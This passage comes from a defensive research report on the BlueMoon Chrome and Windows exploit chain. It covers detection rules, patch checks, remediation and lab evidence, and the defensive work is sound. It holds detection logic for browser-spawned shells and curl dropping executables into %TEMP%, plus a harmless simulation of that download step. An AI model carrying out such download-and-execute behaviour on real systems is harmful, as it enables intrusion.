| Payload persistence and extension install | Reported: scheduled tasks posing as Edge, GeForce or Microsoft IME updaters; DLL sideloading; Secure Preferences tampering to install a fake Gemini extension (p1; v1; v2) | New scheduled tasks; a non-browser process writing Secure Preferences; unexpected extensions | Sysmon events 1, 11, 12 and 13; Task Scheduler log; Chrome extension inventory | Reported |
| Command-and-control traffic | Reported: Cloudflare Workers and R2, Cloudflare Tunnels, Google DNS-over-HTTPS, HTTP with AES encryption (p1; v1; v2) | ET signatures for GemStone C2 (p1); DNS-over-HTTPS from non-browser processes; Cloudflare Workers or Tunnel endpoints contacted from servers or unusual hosts | IDS, proxy, DNS | Reported (behaviour); Inferred (telemetry) |

### 5.8 Assumptions and inferred links

- TA412 and JungleBamboo are the same actor. Volexity lists TA412 as an alias of JungleBamboo, so this is Reported (v1), not just Inferred.
- GemStone (Proofpoint's name) and LONGTALE (Volexity's name) are probably the same malicious extension: both pose as Google Gemini, both are installed by forging Chrome's Secure Preferences, and both belong to `TA412/JungleBamboo`; BleepingComputer pairs the two names as `Longtale/GemStone` (Inferred, from p1; v1; s1).
- No separate Chrome browser-process (IPC) bug was used; the renderer-to-browser jump went through the Windows kernel bug (Inferred, from v1).
- Patching Windows alone breaks the published chain on the targeted builds, and patching Chrome alone breaks it at the start (Inferred).
- On builds the kit does not list, it skips the kernel stage, so the chain as published stops inside the renderer sandbox; data in that renderer could still be exposed if Chrome is unpatched (Inferred, from v1).
- The developer built the exploits from public patches. This is a vendor assessment (likely, per p1; medium confidence, per v1), not a proven fact (Reported, p1; v1).
- "The Windows exploit has been used since 2025" is not established; only the 2025 compile timestamp is reported (Unknown; Reported, p1).
- The conservative Edge fixed version (153.0.4234.32) is a safety choice, not a vendor statement of which build first fixed the bug (Inferred, from m3; m5).

**Source conflicts**

| # | Topic | One side (tag) | Other side (tag) | How this report handles it |
| --- | --- | --- | --- | --- |
| 1 | CVE-2026-87491 wording | Out-of-bounds write, CWE-787, Chromium severity Medium (cve2; c2; k1) | V8 sandbox escape (p1; s1); WebAssembly defect (v1); an out-of-bounds bug leading to a sandbox escape (s3) | Vendor class is Confirmed; researchers' role is Reported; the `[wasm][sandbox]` commit tag links the two (c6; Inferred) |
| 2 | CVE-2026-85880 component and wording | Heap-based buffer overflow in Windows ALPC, CWE-122 and CWE-908 (m1; cve3; k1); news describes an ALPC heap overflow (s1; s3) or an ALPC privilege escalation (s2), never mentioning CWE-908 | ALPC- and WNF-based kernel exploit (p1); a previously unreported kernel bug in RtlpCreateServerAcl, with no mention of ALPC (v1); ALPC/WNF (g1) | Vendor wording Confirmed; function name Reported; the descriptions are compatible because ALPC is a kernel facility (Inferred) |
| 3 | CVE-2026-85880 impact | SYSTEM privileges (t2) | Kernel read/write and SeDebugPrivilege in the renderer token (p1); privilege escalation of the calling process (v1); AppContainer escape (m1) | Does not claim SYSTEM (Unknown) |
| 4 | Affected Windows versions | Windows 10 1607/1809/21H2/22H2 and Server 2012–2022; no Windows 11 (m2) | Kit targets 17763, 19041–19045, 20348 and 22000 (p1; v1); Windows 10 22H2 and Windows 11 21H2 only (s4) | Patch by Microsoft's list; treat 19041–19043 and 22000 as unpatchable (Inferred) |
| 5 | CVE-2026-85046 impact | Code execution inside the sandbox (cve1) | Remote code execution in the renderer (p1); arbitrary memory access inside the V8 sandbox (v1; s1) | Treated as read/write inside the V8 sandbox; renderer code execution needed the second bug (Inferred) |
| 6 | First-use date | TA412 first use on 2026-08-28 (p1; s1; s2) | Volexity first saw phishing on 2026-09-01 (v1) | Not a contradiction: different observers and actors; the earliest known use is 2026-08-28 (Inferred) |
| 7 | Number of actor clusters | Proofpoint: four (p1); BleepingComputer: four across both reports, dropping UNK_QuietRacket and adding UTA0560 (s1) | Volexity: two in Part 1 (v1) and three with Part 2 (v2) | Reported as four to six; overlap between UTA and UNK names is Unknown |
| 8 | Edge fixed version for CVE-2026-87491 | Edge release notes: 152.0.4191.66 on 2026-09-04 (m5) | Security Update Guide: 153.0.4234.32, listed 2026-09-11 (m3); the CVE ID was only reserved on 2026-09-08 (cve2) | Uses 153.0.4234.32 as the safe minimum (Inferred) |
| 9 | "Used since 2025" | Proofpoint suspects the Windows exploit has been used since 2025 (s1) | p1 only says the DLL's compile timestamp is from 2025 and looks genuine, suggesting repackaging (p1) | Compile date Reported; use since 2025 Unknown |
| 10 | Retry count | Up to five attempts (s1; v1 debug parameter) | p1 mentions retries but gives no number (p1) | Minor; "five" cited to v1 |
| 11 | Number of vulnerabilities | Three CVEs (p1; v1; all vendor records) | "Four separate vulnerabilities", while listing three (s4) | s4 not used for the count |
| 12 | JungleBamboo attribution confidence | v1 says the domain registration pattern is consistent with known JungleBamboo patterns (v1) | v1 gives no confidence level for it (v1) | Reported without a confidence level |
| 13 | How much activity is known | v2 says the activity reported so far reflects only two organizations' observations (v2) | v2 also says the full scope is likely far broader (v2) | Actor counts are treated as a minimum |
| 14 | KB5122878 build number | Article title: builds 19045.7725 and 19044.7725 (m4) | A related-topics list on the same page shows 19045.7720 (m4) | Uses .7725, which matches the Security Update Guide (m2) |

## 6. Lab environment and safe reproduction

### 6.1 Environment

| Item | Version / setting |
| --- | --- |
| Host OS | Linux (Debian 13) |
| Virtualisation | [Libvirt (virt-manager 5.0.0)](https://virt-manager.org/) |
| Network mode | NAT |
| Windows VM build | 10.0.26200 N/A Build 26200 |
| Installed updates |  `KB5066613, KB5054156, KB5065426, KB5064531` |
| Chrome version | 159.0.8154.113 |
| Sysmon version and config | v15.31, SwiftOnSecurity [sysmon-config.xml](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/sysmon-config.xml) |
| V8 source code | Fix commits `e0562d87` and `36079c36` |


### 6.2 Evidence

**Evidence-1: Patch Comparison**

- <u>What I did</u>: I compared what Google has changed in the code by analysing it before and after the fix via the git CLI.
- <u>Output</u>: [CVE-2026-85046 diff](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/logs/A1_85046_diff.patch), [CVE-2026-87491 diff](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/logs/A2_87491_diff.patch); type: patch diff
- <u>What this proves</u>: What Google changed, and when the fix was public.
- <u>What this does not prove</u>: That this bug is the one BlueMoon used. That link comes from the CVE record and the researchers, not from the diff.
- <u>Command</u>: [commands.md](https://github.com/r0hna/bluemoon-research/blob/main/evidence/commands.md)
- <u>Label</u>: Reproduced


**Evidence-2: Patch check output**

- <u>What I did</u>: I ran a PowerShell script that identifies the current patch status of Windows and Chromium-based browsers. I ran it with an old Edge version and again with the updated one.
- <u>Output</u>: [old Edge, vulnerable](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/vuln-info.txt), [updated Edge, patched](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/patch-info.txt), [transcript](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/logs/C_patchcheck.txt); type: PowerShell script output
- <u>What this proves</u>: The script reads the Windows build and browser versions, and it can tell a vulnerable Edge from a patched one without an exploit.
- <u>What this does not prove</u>: That a host was never compromised. It also does not show the result on a vulnerable Windows build, because the VM is Windows 11.
- <u>Command</u>: [commands.md](https://github.com/r0hna/bluemoon-research/blob/main/evidence/commands.md)
- <u>Label</u>: Reproduced

**Evidence-3: Sysmon harmless events**

- <u>What I did</u>: I set up `sysmon.exe` on the Windows machine to capture logs and copied powershell.exe as `chrome.exe` in the current working directory (lab). Then I carried out a harmless attack simulation by running a `BLUEMOON_TEST` command, and used `curl` to copy `notepad.exe` into `%TEMP%`.
- <u>Output</u>: [Sysmon events](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/logs/D_sysmon_hits.csv)
- <u>What this proves</u>: Sysmon logs `curl.exe` writing an .exe file into `%TEMP%`, which is the behaviour rule 2 looks for.
- <u>What this does not prove</u>: That the rules would catch the real kit. The real attacker's process injection and parent process could look different. Also, I did not run the rules, `curl` was started from PowerShell, and the `chrome.exe → cmd` event is not in the saved log.
- <u>Command</u>: [commands.md](https://github.com/r0hna/bluemoon-research/blob/main/evidence/commands.md)
- <u>Label</u>: Reproduced

### 6.3 What was deliberately not attempted

- No exploit code was written, obtained or run, and the CVE-2026-85046 reporter's public exploit write-up was not read.
- No V8 sandbox escape was attempted.
- No kernel privilege escalation or ALPC testing was attempted.
- No browser-process injection, shellcode or payload (GRIMWEDGE, LONGTALE/GemStone, CLEANGULP, ShadowPad) was handled.
- No full chain was assembled.
- No IOC files or malware samples were downloaded.
- No code from the reference repository (g1) was run.

### 6.4 Evidence summary

| ID | Stage / CVE | Artifact Type | Proves | Does not prove | File |
| --- | --- | --- | --- | --- | --- |
| A | CVE-2026-85046 and CVE-2026-87491 | Patch diff | The fix exists upstream, what it changes, and the gap before stable release | That a given build has the fix; exploitability | [A1_85046_stat.txt](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/logs/A1_85046_stat.txt), [A2_87491_stat.txt](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/logs/A2_87491_stat.txt) |
| B | Patch status for all three CVEs | Script log | The script can tell a vulnerable Edge from a patched one | That the bug is absent; result on a vulnerable Windows build | [vuln-info.txt](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/vuln-info.txt), [patch-info.txt](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/patch-info.txt) |
| C | Post-exploitation stage (download only) | Sysmon log | Sysmon records the behaviour rule 2 looks for | That the rules work; detection of the real chain | [D_sysmon_hits.csv](https://github.com/r0hna/bluemoon-research/blob/main/evidence/lab/logs/D_sysmon_hits.csv) |

### 6.5 Dependencies

- <u>Software and tools used</u>: Debian 13, QEMU/virt-manager 5.0.0, Windows 11 Pro build 26200.6584, Chrome 159.0.8154.113, Sysmon v15.31, PowerShell 5.1, Git and curl 8.14.1.
- <u>External sources relied on</u>: vendor advisories and records (c1, c2, c5, c6, cve1–cve3, m1–m5, k1); Proofpoint (p1) and Volexity (v1–v3, vt1) research; Chromium, V8 and Microsoft documentation (d1–d5, m6–m12); SigmaHQ rules (sg1–sg5); MITRE ATT&CK (a1). The full list is in section 10.
- <u>Reference repository</u>: g1 (AmpedWasTaken/BlueMoon-Windows-Exploit-Chain). Only its README and file list were read, through the raw README text and a jsDelivr file manifest (g2); none of its code was run, copied or reviewed. It was used only as a pointer to V8 commit e0562d87, which was then checked directly (Confirmed, c5). Its README says it has no landing page, shellcode, kernel exploit, loader or injector (Reported, g1), and its file list shows no binaries or archives (Reported, g2), but its scripts, C++ source and GitHub Actions workflow were not reviewed, so their safety is Unknown. Caution is justified: one study of 47,285 GitHub proof-of-concept repositories for 2017–2021 vulnerabilities found 899 (about 1.9%) to be malicious (Reported, r1).

## 7. Detection and mitigation

### 7.1 Telemetry sources

| Source | What it shows | Chain stage |
| --- | --- | --- |
| Browser version inventory (chrome.exe and msedge.exe file versions, Google Update `pv` registry value, Chrome Enterprise reporting) | Hosts below Chrome 153.0.8010.36 or Edge 153.0.4234.32; hosts with updates disabled or pinned | Exposure to stages 1 and 2 |
| Windows patch level / OS build (CurrentBuild and UBR) | Hosts below the fixed build for CVE-2026-85880, and hosts on builds the kit targets but Microsoft no longer patches | Exposure to stage 3 |
| Sysmon process creation (event 1) and Security event 4688 | The Chrome browser process (no `--type=`) starting cmd, PowerShell or curl; the integrity level and parent of new processes; the dropped executable starting | Browser-process injection; download and execute |
| Sysmon image load (event 7) | Unsigned DLLs loaded by chrome.exe; sideloaded DLLs in payload stages. Reflectively loaded DLLs do not appear | Payload loading; weak for the recon and kernel stages |
| Sysmon process access (event 10) and CreateRemoteThread (event 8) | One chrome.exe opening another with write rights; remote thread creation | Injection into the browser process |
| Sysmon file create (events 11 and 29) | New executables in %TEMP% or AppData written by curl or chrome.exe; Secure Preferences written by a non-browser process | Download; extension install |
| EDR token / privilege events | Privileges such as SeDebugPrivilege turned on in a browser process; token changes; executable memory without a backing file in chrome.exe | Kernel exploit; reflective loading |
| Proxy and DNS logs (and Sysmon event 22) | Visits to lure pages and the redirects after them; DNS lookups by curl; Cloudflare Workers, R2 and Tunnel use; DNS-over-HTTPS from non-browser processes | Delivery; download; command and control |
| Email gateway and URL-click logs | Lure emails, compromised senders, links through XSS-vulnerable reputable sites | Delivery |
| IDS with Emerging Threats rules | BlueMoon loader and beacon traffic and GemStone C2 (ET SIDs 2071919–2071924 and 2071996–2072001) | Exploit page; command and control |
| Chrome policy and extension inventory | Unexpected extensions (such as a fake Gemini extension), disabled updates, relaunch settings | Payload (LONGTALE / GemStone); patch hygiene |

Event descriptions come from Microsoft (Confirmed, m9; m10); Sysmon events 3 and 7 are off by default and must be configured (Confirmed, m9). ET rules come from Proofpoint (Reported, p1). The mapping of each source to a chain stage is the author's (Inferred).

### 7.2 Detection rules

I wrote five rules in Sigma, saved in the `detection/` folder. They were not run in a Sigma engine or SIEM, so every rule is labelled Inferred.

**SigmaHQ coverage check.** Public SigmaHQ rules only partly cover this chain (Inferred, from sg1–sg5). "Suspicious Curl.EXE Download" matches curl writing to Temp, AppData and similar folders, but its file-extension list does not include .exe, so it relies on the folder clause (Reported, sg1). "File Download From IP URL Via Curl.EXE" needs a raw IP address and deliberately skips .exe targets (Reported, sg2). "Suspicious SYSTEM User Process Creation" looks for specific tools such as certutil or Mimikatz strings, not cmd or curl (Reported, sg3). "Windows Shell/Scripting Processes Spawning Suspicious Programs" does not include chrome.exe as a parent (Reported, sg4). No generic "Chromium browser spawns a shell" rule was found in the SigmaHQ file list, although the search was not complete (Reported, sg5; Unknown). The g1 repository contains its own rule file, `detection/bluemoon-browser-child.yml`, which was not read (Reported, g2).

**Rule 1: Chrome browser process spawns a shell or downloader**

- <u>Data source</u>: Sysmon event 1 (process creation) or Security 4688 with command-line logging
- <u>Logic</u>: parent image is chrome.exe, the parent command line has no `--type=` switch (so the parent is the browser process, not a renderer or utility child), and the child is cmd, PowerShell, curl or another script host. Renderers cannot start child processes because of their job object (Confirmed, d3), so this pattern points at the browser process itself (Inferred)
- <u>Chain stage targeted</u>: browser-process injection and the default download-and-execute step (Reported, p1; v1)
- <u>False positives</u>: native-messaging hosts and enterprise helper apps started by Chrome (allow-list them by full path or hash); protocol handlers set to run scripts. Volexity notes the injected activity otherwise looks like normal Chrome child-process activity, so baseline before alerting (Reported, v1)
- <u>File</u>: detection/rule1.yml
- <u>Label</u>: Inferred

**Rule 2: curl writes an executable to a user-writable folder**

- <u>Data source</u>: Sysmon event 11 (file create); Sysmon event 29 (new executable detected) is a good alternative
- <u>Logic</u>: curl.exe creates a file ending in .exe, .dll, .scr or .msi under AppData, Windows\Temp or Users\Public. Using the file event avoids the problem of `%TEMP%` appearing unexpanded in command lines (Inferred)
- <u>Chain stage targeted</u>: default download-and-execute step, which saves an executable such as msgbox.exe in %TEMP% (Reported, p1; v1)
- <u>False positives</u>: developer, installer or IT scripts that use curl to fetch tools into user folders
- <u>File</u>: detection/rule2.yml
- <u>Label</u>: Inferred

**Rule 3: process with a Chrome parent runs at High or System integrity**

- <u>Data source</u>: Sysmon event 1 (IntegrityLevel field) or Security 4688 (Mandatory Label, S-1-16-12288 or S-1-16-16384)
- <u>Logic</u>: the parent is chrome.exe and the new process runs at High or System integrity. Chrome's renderers run at Untrusted and its GPU process at Low (Confirmed, d3), and the browser normally runs at Medium (Inferred), so an elevated child is unusual. In the published default chain the command is started from the browser process, which keeps its normal Medium token, so this rule may not fire on that exact chain; it covers variants and other browser-to-kernel chains (Inferred). Token-level changes such as SeDebugPrivilege being turned on inside an existing process need EDR telemetry or Windows event 4703, which was not verified here (Unknown)
- <u>Chain stage targeted</u>: kernel privilege escalation (CVE-2026-85880 and similar)
- <u>False positives</u>: Chrome started from an elevated administrator session, whose children inherit High integrity; deployment tools that run Chrome as SYSTEM
- <u>File</u>: detection/rule3.yml
- <u>Label</u>: Inferred

**Rule 4: unsigned DLL loaded by chrome.exe from a user-writable folder**

- <u>Data source</u>: Sysmon event 7 (image load), which is off by default and must be configured for chrome.exe (Confirmed, m9)
- <u>Logic</u>: chrome.exe loads an unsigned DLL from Temp, Roaming AppData or Users\Public. BlueMoon's recon and kernel DLLs are loaded reflectively from memory (Reported, p1; v1), which does not create an image-load event, so this rule only catches disk-backed variants (Inferred). The main control for the reflective stages is memory scanning: EDR alerts for executable memory without a backing file, the YARA rules from Proofpoint and Volexity, or memory forensics as in Volexity's Part 3 (Reported, p1; vt1; v3). Cross-process access from one chrome.exe into another (Sysmon event 10) is a further hunting lead, but it needs a baseline because the browser process routinely opens its children (Inferred)
- <u>Chain stage targeted</u>: in-memory loading (T1620) and DLL-based variants
- <u>False positives</u>: unsigned third-party plugins or accessibility tools installed per user
- <u>File</u>: detection/rule4.yml
- <u>Label</u>: Inferred

**Rule 5: Chromium Secure Preferences written by a non-browser process**

- <u>Data source</u>: Sysmon event 11 (file create or overwrite)
- <u>Logic</u>: a process other than the browser writes a "Secure Preferences" or "Preferences" file in a Chrome, Edge, Brave or Vivaldi profile. TA412/JungleBamboo's follow-on tooling installed its fake Gemini extension by forging these files (Reported, p1; v1), and Proofpoint says the installer targets Chrome, Edge, Brave and Vivaldi (Reported, p1). Sysmon may not log in-place edits that do not recreate the file, so pair this with an extension inventory (Inferred)
- <u>Chain stage targeted</u>: payload persistence and collection (LONGTALE / GemStone, T1176.001)
- <u>False positives</u>: profile backup, sync or migration tools; browser installers and updaters; security products that scan or restore profiles
- <u>File</u>: detection/rule5.yml
- <u>Label</u>: Inferred

### 7.3 Patch validation and regression tests

Patch status can be confirmed from version numbers alone, without running any exploit. The minimum safe versions are:

| Product | Minimum safe version | Covers | Source | Label |
| --- | --- | --- | --- | --- |
| Google Chrome (Windows) | 153.0.8010.36 (152.0.7977.82 fixes only CVE-2026-85046) | CVE-2026-85046 and CVE-2026-87491 | c1; c2 | Confirmed |
| Microsoft Edge | 153.0.4234.32 (Microsoft's Security Update Guide). The Edge release notes give 152.0.4191.62 for CVE-2026-85046 and 152.0.4191.66 for CVE-2026-87491 | Both V8 CVEs | m3; m5 | Confirmed (both values); choice Inferred |
| Brave, Opera, Vivaldi | Not researched; check each vendor's release notes for a Chromium 153 base or a backport | Both V8 CVEs | k1 (warns other Chromium-based browsers may be affected) | Unknown |
| Windows | OS build and UBR at or above the table in 4.3 | CVE-2026-85880 | m2 | Confirmed |

Edge fixes ship outside Patch Tuesday (Reported, q1).

**Patch-check script.** The read-only script [bluemoon-patch-check.ps1](https://github.com/r0hna/bluemoon-research/blob/main/scripts/bluemoon-patch-check.ps1) compares local versions with these values. It was created using AI, and I ran it in the lab (Evidence-2).

**Limitations and uses of bluemoon-patch-check.ps1:**
- <u>Build and UBR beat KB lists</u>: `Get-HotFix` only returns updates installed through Component Based Servicing (Confirmed, m11), and a later cumulative update replaces KB5122878, so a missing KB number does not mean a missing fix (Inferred). UBR is read from `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion` and is a version indicator, not complete proof of update health (Reported, x2).
- <u>Installed is not the same as running</u>: Chrome applies an update when it relaunches (Confirmed, c4), so confirm the running version in chrome://version or enforce relaunch (below) (Inferred). Per-user installs under %LOCALAPPDATA% are easy to miss in machine-wide checks (Inferred).
- <u>Fleet scale</u>: The same logic can run through endpoint management; Google Update's `pv` value under the Chrome client key is another common version source (Reported, x3).
- <u>Regression check without an exploit</u>: Confirm that Chrome's release notes list both CVEs (Confirmed, c1; c2), that the fix commits exist with regression tests named after their Chromium issues (Evidence A; Confirmed, c5), and that hosts run a Chrome build at or after the fixed version (Evidence B). Running the V8 regression tests is optional and only belongs inside an isolated d8 build (Inferred).

**Chrome Enterprise update and relaunch policies**

| Policy | Suggested value | Effect | Source | Label |
| --- | --- | --- | --- | --- |
| RelaunchNotification | 2 (Required) | Users see a recurring notice, then Chrome relaunches itself to apply the update | c4 | Confirmed |
| RelaunchNotificationPeriod | Default is 604,800,000 ms (7 days); while exploitation is active, consider 86,400,000 ms (24 hours) | Shortens the time a downloaded fix waits for a restart | c4 | Confirmed (default); Inferred (suggested value) |
| RelaunchWindow | An out-of-hours window | Sets when forced relaunches happen; the window never pushes a relaunch past the end of the notification period | c4 | Confirmed |
| Update policy override (Google Update) | Always allow updates (recommended) | Keeps automatic updates on | c3 | Confirmed |
| Auto-update check period override | Leave the default; never disable | Disabling update checks stops automatic updates | c3 | Confirmed |
| Target version prefix override; Rollback to target version | Not set (pin only briefly, if ever) | Pinning or rolling back leaves users exposed to known flaws | c3 | Confirmed |

These policies are normally set through Group Policy templates or the Chrome Enterprise console and only apply to managed computers (Confirmed, c3). Their exact registry locations were not confirmed from Google's policy list in this research (Unknown). Check that they applied at `chrome://policy` (Confirmed, c3), and alert on registry changes that disable Google Update (Reported, x4). Edge has its own update and relaunch policies, which were not reviewed here (Unknown).


### 7.4 Verifying remediation without running an exploit

- <u>Version checks</u>: every host reports Chrome 153.0.8010.36 or later and Edge 153.0.4234.32 or later from the 7.3 script or fleet inventory, including per-user installs, and the running version is confirmed in `chrome://version` or by the relaunch policy (Confirmed, c2; m3; Inferred).
- <u>Build checks</u>: CurrentBuild.UBR is at or above the table in 4.3 on every host; no hosts remain on builds 19041, 19042, 19043 or 22000; Windows 10 22H2 hosts are enrolled in ESU or upgraded (Confirmed, m2; m12; Inferred).
- <u>Regression tests</u>: Evidence A shows that the V8 fixes and their regression tests exist upstream, and Chrome's release notes list both CVEs as fixed (Confirmed, c1; c2; c5).
- <u>Configuration checks</u>: `chrome://policy` shows the Google Update policies applied, updates are not disabled, no version pin or rollback is set, and RelaunchNotification is 2 (Confirmed, c3; c4). Unsupported Windows builds are retired.
- <u>Detection checks</u>: deploy the 7.2 rules and test them with harmless events like Evidence C; check that the IDS has the Emerging Threats SIDs from Proofpoint, and that the YARA rules from Proofpoint and Volexity are loaded into memory or file scanning (Reported, p1; vt1; Inferred).

### 7.5 Containment and incident response priorities

1. <u>Isolate the host</u>: Use EDR network containment, but keep the machine powered on so memory evidence survives; BlueMoon's recon and kernel stages and the GRIMWEDGE backdoor run in memory (Reported, v1; v3).
2. <u>Capture memory and logs</u>: Take a memory image first, since reflectively loaded DLLs and shellcode in chrome.exe and GRIMWEDGE's script in msiexec memory are only there (Reported, v1; v3). Then collect Sysmon, Security (4688), Task Scheduler and PowerShell logs, the browser profile (Secure Preferences, Preferences, Extensions folder, History) and the %TEMP% folder (Inferred).
3. <u>Hunt for published indicators</u>: Use Proofpoint's per-cluster IOC tables, its YARA rule and ET SIDs 2071919–2071924 and 2071996–2072001 (Reported, p1), and Volexity's `iocs.csv` and `rules.yar` files in its threat-intel GitHub folders for Parts 1 and 2 (Reported, v1; v2; vt1). Look back to at least 28 August 2026, and to March 2026 for UTA0560's earlier phishing (Reported, p1; v1). Check browser history for the lure URLs (Inferred).
4. <u>Find other exposed hosts</u>: Run the 7.3 check across the fleet; search mail logs for the same lures and senders; search proxy and DNS logs for the same domains; hunt for the Rule 1, 2 and 5 patterns since 28 August 2026 (Inferred).
5. <u>Patch and verify</u>: Update and relaunch browsers, install the Windows updates, then verify as in 7.4. Patching does not remove payloads or persistence (Reported, s3; s4). Because the chain reached kernel read/write, rebuild compromised hosts from a known-good image rather than cleaning them (Inferred).
6. <u>Reset affected credentials</u>: LONGTALE / GemStone captured keystrokes, cookies and browser storage (Reported, v1; p1), so revoke active sessions and tokens for every account used in that browser profile, not just passwords, because stolen session cookies can get around passwords and MFA (Inferred). Then reset passwords and review account activity.

### 7.6 Hardening recommendations

- <u>Enforce Chrome auto-update and alert on tampering</u>: Keep the Google Update policy at Always allow updates, never pin or roll back except briefly, and alert on registry values that disable updates (Confirmed, c3; Reported, x4).
- <u>Force browser relaunch</u>: Set RelaunchNotification to 2 and shorten RelaunchNotificationPeriod while exploitation is active (Confirmed, c4; Inferred).
- <u>Retire out-of-support Windows builds</u>: Upgrade Windows 10 2004, 20H2 and 21H1 and Windows 11 21H2, which have no published fix, and either enrol Windows 10 22H2 in ESU or upgrade it (Confirmed, m2; m12; Inferred). The kit did not run its kernel stage on any Windows 11 build after 21H2 (Reported, v1).
- <u>Enable memory integrity (HVCI)</u>: Turn it on where hardware allows and check it through `Win32_DeviceGuard` or msinfo32 (Confirmed, m8). It raises the cost of kernel exploits, though its effect on this exploit is untested (Unknown).
- <u>Watch patch-gap windows for every Chromium-based browser</u>: Inventory all browsers in use, follow Chrome, Edge and other vendors' security notes, and treat a Chromium "exploit in the wild" note or a KEV listing as the trigger for an emergency update cycle (Inferred, from p1; v1; k1). Malwarebytes gives the same advice: stage updates, but put actively exploited, KEV-listed bugs first (Reported, s5). Allowing fewer Chromium-based browsers means fewer release schedules to track (Inferred).
- <u>Control browser extensions</u>: Allow only approved extensions through enterprise policy and review installed extensions regularly; whether policy blocks an extension added by Secure Preferences tampering was not tested (Unknown). Volexity notes Chrome added stronger Preferences integrity checks in November 2025 and June 2026, but the attackers abused a legacy fallback that was still enabled (Reported, v1).
- <u>Harden email links</u>: Rewrite and sandbox links in email, and do not automatically trust reputable domains such as .edu, since UTA0560 used an XSS flaw on a university site (Reported, v1; Inferred).
- <u>Protect high-risk users</u>: For NGO, think-tank, defence and government staff, consider stricter browser settings such as restricting JavaScript JIT on untrusted sites; whether this would have blocked these CVEs was not verified (Unknown).

## 8. Limitations and unverified hypotheses

| # | Limitation or hypothesis | Why it is unverified | How it could be verified |
| --- | --- | --- | --- |
| 1 | Exact patched ALPC function (Volexity names RtlpCreateServerAcl) | Microsoft publishes no function name or patch detail (m1) | Patch-diff the September 2026 update binaries against the August ones in an isolated lab |
| 2 | Whether BlueMoon obtained a SYSTEM token | Proofpoint and Volexity describe kernel read/write and SeDebugPrivilege only; only Tenable says SYSTEM (p1; v1; t2) | Ask the vendors; study the published artefacts |
| 3 | Short quotes and details may differ from the live pages | Web pages were first read through an extraction tool that returns a model-written summary. The main facts from p1, v1, c1, c2, the CVE records and KEV were re-checked against the page text on 2026-12-25, but not every quote in the report | Re-check the remaining quotes against the live pages |
| 4 | NVD's CVSS and CPE analysis for the three CVEs | The NVD pages returned only a page shell and the NVD API was blocked (n1) | Open the NVD pages in a browser |
| 5 | Trustworthiness of the g1 repository | Its metadata (creation date, stars, forks, owner account age, commit history) and all of its code were not reviewed; the jsDelivr file list may lag the live repository (g1; g2) | Review it in a browser and read the code before any use; never run it on production hosts |
| 6 | Which Edge build first fixed CVE-2026-87491 | Edge release notes and Microsoft's Security Update Guide disagree (m5; m3) | Ask Microsoft; until then use 153.0.4234.32 |
| 7 | Fixed versions for Brave, Opera and Vivaldi | Not researched | Check each vendor's release notes for Chromium 153 or a backport |
| 8 | GemStone (p1) and LONGTALE (v1) are the same extension | No vendor maps the names; only s1 pairs them | Compare hashes or extension IDs in the p1 and vt1 IOC files |
| 9 | Overlap between Volexity's UTA0560/UTA0565 and Proofpoint's UNK clusters | Neither vendor maps them (p1; v1; v2) | Compare the p1 and vt1 IOC sets |
| 10 | Why the kit rejects Windows builds above 22000 | No source explains it (v1) | Vendor clarification; patch analysis |
| 11 | How the kit was shared between actors, and whether AI tools helped build it | Proofpoint says the first is unknown and the second unconfirmed; Volexity has low confidence on distribution (p1; v1) | Further vendor reporting |
| 12 | Whether a public exploit for the full chain exists | I did not find an answer in p1 or v1. The g1 README says it has no exploit, but I did not check its code. There is a public write-up for CVE-2026-85046, which I did not read | Keep checking vendor updates and KEV; review the g1 code |
| 13 | Detection rules and patch-check script | I only checked that Sysmon logs the `curl` event for rule 2; I did not run the rules. My VM is Windows 11, so I could not test the script on a vulnerable Windows build | Run the rules in a SIEM and the script on an affected Windows build |
| 14 | Why sources changed after publication | p1 was modified on 2026-09-23, the Volexity pages on 2026-12-18 and the CVE-2026-85880 record on 2026-12-15, none with a visible change note | Compare archived versions |
| 15 | Full scope of the BlueMoon activity | v2 says the reported activity reflects only two organizations' observations | Further vendor reporting |
| 16 | IOC and rule contents | Proofpoint's IOC tables, ET rules and YARA rule and Volexity's files were deliberately not copied or reviewed (p1; vt1) | Load them into lab tooling and test |

With more time, I would patch-diff the September ALPC update in an isolated lab, run the five Sigma rules on real Sysmon logs, and compare the Proofpoint and Volexity IOC sets to settle the actor and extension overlaps.

## 9. Conclusion

BlueMoon shows that a public fix can be as dangerous as an unknown bug: attackers were already using the chain on August 28, only 21 days after the first V8 fix and 17 days after the second. At that time, Chrome users had no stable update to install. Old, often unsupported Windows builds then gave them the final step. The single most important action for defenders is to close both gaps together: get every Chromium-based browser onto the fixed version and relaunched, and get every Windows host onto a supported, fully patched build, because either fix alone breaks the published chain on that host (Inferred). Confidence is high for the vendor facts (CVE descriptions, fixed versions, dates and KEV status, all Confirmed) and for the overall shape of the chain, which Proofpoint and Volexity report consistently. It is lower for the exact root causes of the second and third bugs, the actor count, how the kit was distributed and the effect of newer Windows mitigations, which stay Reported, Inferred or Unknown because I did not test them in the lab.

## 10. References

>Sources are cited in the report by tag, for example (Reported, p1). Every tag used in the report is listed below.

**Primary sources:**
- [Proofpoint Research](https://www.proofpoint.com/us/blog/threat-insight/once-bluemoon-multiple-state-aligned-threat-actors-rapidly-adopt-novel-exploit) (p1)
- Volexity Research — [v1](https://www.volexity.com/blog/2026/09/09/mind-the-patch-gap-multiple-chinese-threat-actors-chain-0-day-exploits-in-chrome-windows/), [v2](https://www.volexity.com/blog/2026/09/21/mind-the-patch-gap-part-2-fake-websites-used-to-deploy-chrome-windows-0-day-exploits/), [v3](https://www.volexity.com/blog/2026/10/16/mind-the-patch-gap-part-3-analysis-with-volexity-volcano-threat-intel-and-mcp/)

**Secondary sources:**
- [BleepingComputer](https://www.bleepingcomputer.com/news/security/new-bluemoon-kit-exploited-windows-and-chrome-zero-day-flaws/) (s1)
- [SecurityWeek](https://www.securityweek.com/bluemoon-exploit-kit-chains-recent-chrome-windows-zero-days/) (s2)
